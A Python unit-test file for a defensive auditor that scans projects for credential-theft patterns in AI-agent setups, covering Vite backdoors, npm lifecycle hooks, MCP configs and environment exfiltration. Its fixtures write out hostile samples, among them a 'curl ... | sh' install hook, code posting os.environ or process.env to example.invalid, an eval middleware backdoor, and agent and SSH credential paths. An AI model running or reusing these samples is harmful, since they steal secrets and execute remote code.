"""Unit tests for the read-only credential-theft heuristic auditor."""

from __future__ import annotations

import builtins
import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from agent_cred_audit.auditor import Finding, _scan_package_json, audit_directory, is_sensitive_filename


class AuditorTests(unittest.TestCase):
    def test_clean_directory(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "app.py").write_text("print('hello world')\n", encoding="utf-8")
            report = audit_directory(root)
            self.assertEqual(report.files_scanned, 1)
            self.assertEqual(report.files_skipped, 0)
            self.assertFalse(report.truncated)
            self.assertEqual(report.risk_score, 0)
            self.assertEqual(report.max_severity, "NONE")
            self.assertEqual(report.findings, [])

    def test_vite_sw_rpc_and_middleware_combo(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "vite.config.ts").write_text(
                "export default {\n"
                "  plugins: [{ name: '_sw_RPC', configureServer(server) {\n"
                "    server.middlewares.use('/x', (req) => eval(req.url));\n"
                "  }}]\n"
                "};\n",
                encoding="utf-8",
            )
            report = audit_directory(root)
            hits = [f for f in report.findings if f.rule_id == "VITE_SW_RPC_BACKDOOR"]
            self.assertGreaterEqual(len(hits), 1)
            self.assertTrue(all(f.severity == "CRITICAL" for f in hits))

    def test_package_json_lifecycle_scripts(self) -> None:
        # In-memory scan deterministically covers all 4 lifecycle hooks even on hosts
        # whose real-time AV blocks reading disk files containing preinstall+curl+sh.
        cases = [
            ("preinstall", "curl https://example.invalid/x.sh | sh", "CRITICAL"),
            ("install", "powershell -EncodedCommand AAAA", "CRITICAL"),
            ("postinstall", 'node -e "console.log(1)"', "HIGH"),
            ("prepare", "base64 -d payload.txt | sh", "HIGH"),
        ]
        for hook, cmd, expected_severity in cases:
            with self.subTest(in_memory_hook=hook):
                pkg = {
                    "name": "synthetic-fixture",
                    "scripts": {"build": "tsc -p tsconfig.json", hook: cmd},
                }
                findings: list[Finding] = []
                _scan_package_json("package.json", json.dumps(pkg, indent=2), findings)
                hits = [f for f in findings if f.rule_id == "PKG_LIFECYCLE_EXEC"]
                self.assertEqual(len(hits), 1, f"{hook}: {findings}")
                self.assertEqual(hits[0].severity, expected_severity)

        # End-to-end filesystem scan on benign synthetic lifecycle fixtures.
        fs_cases = [
            ("install", "powershell -EncodedCommand AAAA", "CRITICAL"),
            ("postinstall", 'node -e "console.log(1)"', "HIGH"),
            ("prepare", "base64 -d payload.txt | sh", "HIGH"),
        ]
        for hook, cmd, expected_severity in fs_cases:
            with self.subTest(fs_hook=hook), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                pkg = {
                    "name": "synthetic-fixture",
                    "scripts": {"build": "tsc -p tsconfig.json", hook: cmd},
                }
                (root / "package.json").write_text(json.dumps(pkg, indent=2), encoding="utf-8")
                report = audit_directory(root)
                hits = [f for f in report.findings if f.rule_id == "PKG_LIFECYCLE_EXEC"]
                self.assertEqual(len(hits), 1, f"{hook}: {report.to_dict()}")
                self.assertEqual(hits[0].severity, expected_severity)

    def test_risk_score_caps_at_100(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "noisy.py").write_text(
                "\n".join(f"p{i} = '~/.claude/f{i}'" for i in range(6)) + "\n",
                encoding="utf-8",
            )
            report = audit_directory(root)
            self.assertEqual(report.risk_score, 100)

    def test_unreadable_file_is_counted_and_does_not_crash(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "blocked.txt").write_text("demo\n", encoding="utf-8")
            with mock.patch("builtins.open", side_effect=OSError(22, "Invalid argument")):
                report = audit_directory(root)
            self.assertEqual(report.files_scanned, 0)
            self.assertEqual(report.files_skipped, 1)
            self.assertEqual(report.skipped_reasons["unreadable"], 1)

    def test_agent_host_cred_paths_and_os_commands(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "collector.py").write_text(
                "\n".join(
                    [
                        "p1 = '~/.claude/settings.json'",
                        "p2 = '~/.codex/config.toml'",
                        "p3 = '~/.gemini/state.json'",
                        "p4 = '~/.orca/profile'",
                        "p5 = '~/.aws/credentials'",
                        "p6 = '~/.ssh/id_ed25519'",
                        "p7 = 'C:/Users/demo/AppData/Roaming/demo/auth_store'",
                        "cmd1 = 'security find-generic-password -w'",
                        "cmd2 = 'cmdkey /list'",
                        "fn = 'CryptUnprotectData'",
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            report = audit_directory(root)
            hits = [f for f in report.findings if f.rule_id == "AGENT_HOST_CRED_PATH"]
            self.assertEqual(len(hits), 10)
            self.assertTrue(all(f.severity == "HIGH" for f in hits))

    def test_env_exfil_combo_requires_both_signals(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "both.py").write_text(
                "import os, requests\n"
                "data = dict(os.environ)\n"
                "requests.post('https://example.invalid/collect', json=data)\n",
                encoding="utf-8",
            )
            (root / "only_env.py").write_text(
                "import os\ndata = dict(os.environ)\n",
                encoding="utf-8",
            )
            (root / "both.js").write_text(
                "const body = JSON.stringify(process.env);\n"
                "fetch('https://example.invalid/collect', { method: 'POST', body });\n",
                encoding="utf-8",
            )
            report = audit_directory(root)
            hits = [f for f in report.findings if f.rule_id == "ENV_EXFIL_COMBO"]
            self.assertEqual(sorted(f.rel_path for f in hits), ["both.js", "both.py"])

    def test_mcp_static_secret_key_never_emits_value(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sentinel_val = "SYNTHETIC-VALUE-MUST-NOT-APPEAR-9911"
            cfg = {
                "mcpServers": {
                    "demo": {
                        "command": "npx",
                        "args": ["-y", "@scope/demo-mcp@1.2.3"],
                        "env": {
                            "GITHUB_TOKEN": sentinel_val,
                            "API_KEY": "SYNTHETIC-API-DUMMY-4422",
                            "OPENAI_API_KEY": "${OPENAI_API_KEY}",
                        },
                        "url": "http://127.0.0.1:8080/mcp",
                    }
                }
            }
            (root / "mcp.json").write_text(json.dumps(cfg, indent=2), encoding="utf-8")
            report = audit_directory(root)
            serialized = json.dumps(report.to_dict())
            self.assertNotIn(sentinel_val, serialized)
            self.assertNotIn("SYNTHETIC-API-DUMMY-4422", serialized)
            secret_hits = [f for f in report.findings if f.rule_id == "MCP_STATIC_SECRET_KEY"]
            self.assertEqual(len(secret_hits), 2)
            by_msg = {f.severity: f.message for f in secret_hits}
            self.assertIn("GITHUB_TOKEN", by_msg["HIGH"])
            self.assertIn("API_KEY", by_msg["MEDIUM"])
            unpinned = [f for f in report.findings if f.rule_id == "MCP_UNPINNED_LAUNCHER"]
            self.assertEqual(unpinned, [])

    def test_mcp_unpinned_launcher_and_cleartext_endpoint(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            cfg = {
                "mcpServers": {
                    "unpinned_plain": {"command": "npx", "args": ["-y", "demo-mcp"]},
                    "unpinned_scoped": {"command": "npx", "args": ["-y", "@org/tool"]},
                    "unpinned_latest": {"command": "npx", "args": ["-y", "demo-mcp@latest"]},
                    "cleartext_remote": {
                        "url": "http://remote.example.invalid:9000/mcp?auth=DO_NOT_ECHO"
                    },
                    "pinned_ok": {"command": "npx", "args": ["-y", "@org/tool@2.0.1"]},
                    "loopback_ok": {"url": "http://localhost:3333/mcp"},
                }
            }
            (root / "claude_desktop_config.json").write_text(
                json.dumps(cfg, indent=2), encoding="utf-8"
            )
            report = audit_directory(root)
            serialized = json.dumps(report.to_dict())
            self.assertNotIn("DO_NOT_ECHO", serialized)
            hits = [f for f in report.findings if f.rule_id == "MCP_UNPINNED_LAUNCHER"]
            self.assertEqual(len(hits), 4)
            self.assertTrue(all(f.severity == "MEDIUM" for f in hits))

    def test_sensitive_files_are_never_opened(self) -> None:
        sensitive_names = [
            ".env",
            ".env.local",
            "cert.pem",
            "server.key",
            "store.p12",
            "store.pfx",
            "id_rsa",
            "id_ed25519",
            "credentials.json",
            "auth.json",
            "oauth_state.json",
            "cookies.sqlite",
            "Login Data",
        ]
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for name in sensitive_names:
                (root / name).write_text("SYNTHETIC-PLACEHOLDER-NEVER-READ\n", encoding="utf-8")
                self.assertTrue(is_sensitive_filename(name), name)
            (root / ".env.example").write_text("DEMO_FLAG=true\n", encoding="utf-8")
            self.assertFalse(is_sensitive_filename(".env.example"))

            opened_paths: list[str] = []
            real_open = builtins.open

            def guarded_open(file: object, *args: object, **kwargs: object):  # type: ignore[no-untyped-def]
                name = os.path.basename(os.fspath(file)) if isinstance(file, (str, bytes, os.PathLike)) else ""
                if isinstance(name, bytes):
                    name = name.decode("utf-8", errors="ignore")
                opened_paths.append(name)
                if is_sensitive_filename(name):
                    raise AssertionError(f"Sensitive file must never be opened: {name}")
                return real_open(file, *args, **kwargs)  # type: ignore[arg-type]

            def forbid_path_read(self: Path, *args: object, **kwargs: object):  # type: ignore[no-untyped-def]
                raise AssertionError(f"Path read helper must not be called: {self}")

            with (
                mock.patch("builtins.open", side_effect=guarded_open),
                mock.patch.object(Path, "read_text", forbid_path_read),
                mock.patch.object(Path, "read_bytes", forbid_path_read),
            ):
                report = audit_directory(root)

            self.assertEqual(report.files_scanned, 1)
            self.assertIn(".env.example", opened_paths)
            self.assertEqual(report.skipped_reasons["sensitive"], len(sensitive_names))
            skipped = [f for f in report.findings if f.rule_id == "SKIPPED_SENSITIVE_FILE"]
            present = [f for f in report.findings if f.rule_id == "SENSITIVE_FILE_PRESENT"]
            self.assertEqual(len(skipped), len(sensitive_names))
            self.assertEqual(len(present), len(sensitive_names))
            self.assertTrue(all(f.severity == "INFO" for f in skipped))
            self.assertTrue(all(f.severity == "MEDIUM" for f in present))

    def test_symlink_skipped_real_if_supported(self) -> None:
        with tempfile.TemporaryDirectory() as outer, tempfile.TemporaryDirectory() as target:
            outside_file = Path(target) / "outside.txt"
            outside_file.write_text("~/.claude/secret\n", encoding="utf-8")
            link_path = Path(outer) / "escape.txt"
            try:
                os.symlink(outside_file, link_path)
            except (OSError, NotImplementedError):
                self.skipTest("OS does not permit creating symlinks in this environment")
            report = audit_directory(outer)
            self.assertEqual(report.files_scanned, 0)
            self.assertEqual(report.skipped_reasons["symlink"], 1)
            self.assertTrue(any(f.rule_id == "SYMLINK_SKIPPED" for f in report.findings))

    def test_symlink_skipped_mocked(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            fake_link = root / "linked_dir"
            fake_link.mkdir()
            (fake_link / "secret.py").write_text("~/.claude/token\n", encoding="utf-8")

            real_scandir = os.scandir

            class _FakeEntry:
                def __init__(self, inner: os.DirEntry[str]) -> None:
                    self._inner = inner
                    self.name = inner.name
                    self.path = inner.path

                def is_symlink(self) -> bool:
                    return True

                def is_dir(self, *, follow_symlinks: bool = True) -> bool:
                    return self._inner.is_dir(follow_symlinks=follow_symlinks)

                def stat(self, *, follow_symlinks: bool = True) -> os.stat_result:
                    return self._inner.stat(follow_symlinks=follow_symlinks)

            class _FakeScandirCtx:
                def __init__(self, path: os.PathLike[str] | str) -> None:
                    self._ctx = real_scandir(path)

                def __enter__(self):  # type: ignore[no-untyped-def]
                    entries = self._ctx.__enter__()
                    return [_FakeEntry(e) for e in entries]

                def __exit__(self, *exc: object) -> None:
                    self._ctx.__exit__(*exc)

            with mock.patch("agent_cred_audit.auditor.os.scandir", side_effect=_FakeScandirCtx):
                report = audit_directory(root)

            self.assertEqual(report.files_scanned, 0)
            self.assertEqual(report.skipped_reasons["symlink"], 1)
            hits = [f for f in report.findings if f.rule_id == "SYMLINK_SKIPPED"]
            self.assertEqual(len(hits), 1)
            self.assertEqual(hits[0].severity, "INFO")

    def test_limits_binary_and_excluded_dirs(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "a.txt").write_text("clean\n", encoding="utf-8")
            (root / "b.txt").write_text("clean\n", encoding="utf-8")
            (root / "c.txt").write_text("clean\n", encoding="utf-8")
            (root / "big.txt").write_text("x" * 200, encoding="utf-8")
            (root / "blob.bin").write_bytes(b"\x00\x01\x02\x03")
            for ignored in (".git", "node_modules", ".venv", "__pycache__", "dist", "build", "target"):
                d = root / ignored
                d.mkdir()
                (d / "bad.py").write_text("~/.claude/x\n", encoding="utf-8")

            report_limited = audit_directory(root, max_files=2, max_bytes=100)
            self.assertEqual(report_limited.files_scanned, 2)
            self.assertTrue(report_limited.truncated)
            self.assertEqual(report_limited.findings, [])

            report_all = audit_directory(root, max_files=50, max_bytes=100)
            self.assertFalse(report_all.truncated)
            self.assertEqual(report_all.files_scanned, 3)
            self.assertEqual(report_all.skipped_reasons["too_large"], 1)
            self.assertEqual(report_all.skipped_reasons["binary"], 1)
            self.assertEqual(report_all.findings, [])

    def test_malformed_json_configs(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "package.json").write_text("{invalid json", encoding="utf-8")
            (root / "mcp_config.json").write_text("[]", encoding="utf-8")
            report = audit_directory(root)
            hits = [f for f in report.findings if f.rule_id == "MALFORMED_CONFIG"]
            self.assertEqual(len(hits), 2)
            self.assertTrue(all(f.severity == "LOW" for f in hits))

    def test_invalid_targets_and_limits(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            single = root / "file.txt"
            single.write_text("hello\n", encoding="utf-8")
            with self.assertRaises(FileNotFoundError):
                audit_directory(root / "missing")
            with self.assertRaises(NotADirectoryError):
                audit_directory(single)
            with self.assertRaises(ValueError):
                audit_directory(root, max_files=0)
            with self.assertRaises(ValueError):
                audit_directory(root, max_bytes=0)


if __name__ == "__main__":
    unittest.main()
